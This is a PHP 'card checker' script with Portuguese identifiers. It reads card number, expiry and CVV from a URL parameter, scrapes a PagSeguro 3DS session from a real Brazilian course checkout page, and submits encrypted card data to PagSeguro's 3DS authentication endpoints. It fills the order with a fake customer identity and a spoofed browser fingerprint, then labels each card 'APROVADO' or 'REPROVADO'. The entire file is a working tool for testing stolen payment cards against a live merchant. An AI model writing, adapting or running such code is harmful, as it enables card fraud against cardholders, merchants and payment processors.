<?php
deletarCookies();
error_reporting(0);
ignore_user_abort(true);

$CHAVE_PUBLICA = 'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAyrSqEWRBCqxyhan2TLZK6Hjt+wvu9VUrE59oLEfsjtm0DpGwfjv4Uy4lXgANDwc6wwjyAPl8coW4nwb+unQbgCKuNxENmbDAdnLBus9BD6PhtTGi99lxJElQstg6Evh8nUj5phIMcXBqeo6bnV1c8lHGKQhupKMTgVHnKY9l7W5h2D9Ah/ctqB5iNO5rz6zEpOiyFxl4yc7gqth8WuUYwkC2o5Gkihf4VfU/wh5QxQC1TJMKSYdG0jl9g5sM9OSZ28T6LxCRecgsuMkDx9s6NtZ7IfpGQ0KsSECDQTemIRiU+pxBivpnDr2vFEf28VvmDT5/7yBDHa5S2GKl5ZroewIDAQAB';

function deletarCookies() {
    if (file_exists("cookies.txt")) {
        unlink("cookies.txt");
    }
}

function criptografarCartao($numero, $mes, $ano, $cvv) {
    global $CHAVE_PUBLICA;
    $pan = preg_replace('/\D/', '', $numero);
    $mes = str_pad($mes, 2, '0', STR_PAD_LEFT);
    $ano = strlen($ano) == 2 ? '20' . $ano : $ano;
    $holder = "TITULAR DO CARTAO";
    $timestamp = round(microtime(true) * 1000);
    $payload = "$pan;$cvv;$mes;$ano;$holder;$timestamp";
    $linhas = str_split($CHAVE_PUBLICA, 64);
    $pem = "-----BEGIN PUBLIC KEY-----\n" . implode("\n", $linhas) . "\n-----END PUBLIC KEY-----";
    $chavePublica = openssl_pkey_get_public($pem);
    if (!$chavePublica) {
        return null;
    }
    openssl_public_encrypt($payload, $criptografado, $chavePublica, OPENSSL_PKCS1_PADDING);
    return base64_encode($criptografado);
}

function limparHTML($texto) {
    if (!$texto) return "";
    $texto = preg_replace('/<script[^>]*>.*?<\/script>/is', '', $texto);
    $texto = preg_replace('/<style[^>]*>.*?<\/style>/is', '', $texto);
    $substituicoes = [
        '&nbsp;' => ' ', '&eacute;' => 'é', '&ccedil;' => 'ç', '&atilde;' => 'ã', 
        '&ecirc;' => 'ê', '&#234;' => 'ê', '&#225;' => 'á', '&#231;' => 'ç', 
        '&#227;' => 'ã', '&#243;' => 'ó'
    ];
    $texto = strtr($texto, $substituicoes);
    $texto = preg_replace('/<br\s*\/?>/i', "\n", $texto);
    $texto = preg_replace('/<[^>]*>/', ' ', $texto);
    $texto = preg_replace('/\s+/', ' ', $texto);
    return trim($texto);
}

function extrairSessaoPagSeguro($html) {
    if (preg_match('/var\s+pagseguro_connect_3d_session\s*=\s*[\'"]([^\'"]+)[\'"]/i', $html, $match)) {
        return $match[1];
    }
    return null;
}

function extrairMensagem($html) {
    $padroes = [
        '/<p[^>]*id="Body1"[^>]*>(.*?)<\/p>/is',
        '/<div class="challengeInfoText">(.*?)<\/div>/is',
        '/id="CredentialId-0a-label">(.*?)<\/label>/is',
        '/id="info_message_auth">(.*?)<\/div>/is',
        '/<div class="container_body_text">(.*?)<\/div>/is'
    ];
    foreach ($padroes as $padrao) {
        if (preg_match($padrao, $html, $match)) {
            $texto = limparHTML($match[1]);
            if (!empty($texto)) {
                return $texto;
            }
        }
    }
    return "";
}

$lista = $_GET['lista'];
$lista = str_replace(" " , "|", $lista);
$lista = str_replace("%20", "|", $lista);
$lista = preg_replace('/[ -]+/' , '-' , $lista);
$lista = str_replace("/" , "|", $lista);
$separar = explode("|", $lista);
$cc = $separar[0];
$mes = $separar[1];
$ano = $separar[2];
$cvv = $separar[3];

switch($ano){
case 2024: $ano = "24"; break;
case 2025: $ano = "25"; break;
case 2026: $ano = "26"; break;
case 2027: $ano = "27"; break;
case 2028: $ano = "28"; break;
case 2029: $ano = "29"; break;
case 2030: $ano = "30"; break;
case 2031: $ano = "31"; break;
case 2032: $ano = "32"; break;
case 2033: $ano = "33"; break;
case 2034: $ano = "34"; break;
case 2035: $ano = "35"; break;
case 2036: $ano = "36"; break;
case 2037: $ano = "37"; break;
case 2038: $ano = "38"; break;
case 2039: $ano = "39"; break;
}

$hash_criptografado = criptografarCartao($cc, $mes, $ano, $cvv);

if (!$hash_criptografado) {
    echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv;
    exit;
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);

curl_setopt($ch, CURLOPT_URL, 'https://pay.udqacademy.com.br/step/checkout-quimica-geral-anual/');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'user-agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
    'accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'sec-ch-ua: "Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile: ?1',
    'sec-ch-ua-platform: "Android"'
));
$html_checkout = curl_exec($ch);
$sessao_pagseguro = extrairSessaoPagSeguro($html_checkout);

if(!$sessao_pagseguro) {
    echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv;
    exit;
}

$payload_auth = '{"paymentMethod":{"type":"CREDIT_CARD","installments":1,"card":{"encrypted":"'.$hash_criptografado.'"}},"dataOnly":false,"customer":{"name":"kejdjjdd dnndjdnnd","email":"r4indopix@gmail.com","phones":[{"country":"55","area":"11","number":"916330943","type":"MOBILE"}]},"amount":{"value":66000,"currency":"BRL"},"billingAddress":{"street":"Rua não informada","number":"n/d","complement":"n/d","regionCode":"SP","country":"BRA","city":"n/d","postalCode":"00000000"},"deviceInformation":{"httpBrowserColorDepth":24,"httpBrowserJavaEnabled":false,"httpBrowserJavaScriptEnabled":true,"httpBrowserLanguage":"pt-BR","httpBrowserScreenHeight":1000,"httpBrowserScreenWidth":450,"httpBrowserTimeDifference":180,"httpDeviceChannel":"Browser","userAgentBrowserValue":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"}}';

curl_setopt($ch, CURLOPT_URL, 'https://sdk.pagseguro.com/checkout-sdk/3ds/authentications');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $payload_auth);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'authorization: '.$sessao_pagseguro,
    'content-type: application/json',
    'origin: https://pay.udqacademy.com.br',
    'referer: https://pay.udqacademy.com.br/step/checkout-quimica-geral-anual/',
    'user-agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
    'accept: */*',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'sec-ch-ua: "Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile: ?1',
    'sec-ch-ua-platform: "Android"',
    'sec-fetch-dest: empty',
    'sec-fetch-mode: cors',
    'sec-fetch-site: cross-site'
));
$resposta_auth = curl_exec($ch);
$dados_auth = json_decode($resposta_auth, true);
$three_ds_id = $dados_auth['id'] ?? '';

if(!$three_ds_id) {
    $status = $dados_auth['status'] ?? '';
    $mensagem = $dados_auth['message'] ?? '';
    $output = $status;
    if (!empty($mensagem)) {
        $output .= " - " . $mensagem;
    }
    echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' - ' . $output;
    exit;
}

curl_setopt($ch, CURLOPT_URL, 'https://sdk.pagseguro.com/checkout-sdk/3ds/authentications/'.$three_ds_id);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, '');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'authorization: '.$sessao_pagseguro,
    'content-type: application/json',
    'content-length: 0',
    'origin: https://pay.udqacademy.com.br',
    'referer: https://pay.udqacademy.com.br/step/checkout-quimica-geral-anual/',
    'user-agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
));
$resposta_confirm = curl_exec($ch);
$dados_confirm = json_decode($resposta_confirm, true);

if(isset($dados_confirm['status']) && $dados_confirm['status'] === 'SUCCESS') {
    echo '<span class="badge badge-success">✅ APROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv;
} elseif(isset($dados_confirm['status']) && $dados_confirm['status'] === 'REQUIRE_CHALLENGE') {
    $challenge = $dados_confirm['challenge'] ?? [];
    $acs_url = $challenge['acsUrl'] ?? '';
    $creq = $challenge['payload'] ?? '';
    
    if($acs_url && $creq) {
        curl_setopt($ch, CURLOPT_URL, $acs_url);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, 'creq='.$creq);
        curl_setopt($ch, CURLOPT_HTTPHEADER, array(
            'content-type: application/x-www-form-urlencoded',
            'origin: https://pay.udqacademy.com.br',
            'referer: https://pay.udqacademy.com.br/step/checkout-quimica-geral-anual/'
        ));
        $resposta_challenge = curl_exec($ch);
        $mensagem = extrairMensagem($resposta_challenge);
        
        if(!empty($mensagem)) {
            echo '<span class="badge badge-success">✅ APROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' - ' . $mensagem;
        } else {
            $status = $dados_confirm['status'] ?? '';
            echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' - ' . $status;
        }
    } else {
        $status = $dados_confirm['status'] ?? '';
        echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' - ' . $status;
    }
} else {
    $status = $dados_confirm['status'] ?? '';
    $mensagem = $dados_confirm['message'] ?? '';
    $output = $status;
    if (!empty($mensagem)) {
        $output .= " - " . $mensagem;
    }
    echo '<span class="badge badge-danger">❌ REPROVADO</span> ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' - ' . $output;
}

curl_close($ch);
if (file_exists("cookies.txt")) {
    unlink("cookies.txt");
}
?>